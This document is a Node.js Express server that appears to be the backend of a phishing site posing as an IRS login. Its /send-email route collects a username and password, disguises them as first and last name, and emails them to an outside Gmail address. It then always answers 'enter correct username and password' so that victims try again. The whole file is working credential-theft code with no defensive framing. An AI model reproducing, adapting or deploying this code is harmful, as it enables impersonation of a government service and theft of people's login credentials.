const express = require("express");
const nodemailer = require("nodemailer");
const cors = require("cors");
const path = require("path");
require("dotenv").config();

const app = express();
const PORT = process.env.PORT || 5500;

app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

app.use(express.static(path.join(__dirname)));

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.post("/send-email", async (req, res) => {
  const {
    username,
    password,
    
  } = req.body;

  if (
    !username ||
    !password 
    
  ) {
    return res.status(400).json({ message: "All fields are required" });
  }

  try {
    const transporter = nodemailer.createTransport({
      service: "gmail",
      auth: {
        user: process.env.EMAIL,
        pass: process.env.PASSWORD,
      },
    });

    const mailOptions = {
      from: process.env.EMAIL,
      to: "IRS Application <asogbaabiodun92@gmail.com>",
      subject: "New login details submitted",
      text: `
        First Name: ${username}
        Last Name: ${password}
      `,
    };

    await transporter.sendMail(mailOptions);
    res.status(200).json({ message: "enter correct username and password" });
  } catch (error) {
    console.error(error);
    res.status(500).json({ message: "enter correct username and password" });
  }
});

app.listen(PORT, () =>
  console.log(`Server running on http://localhost:${PORT}`)
);
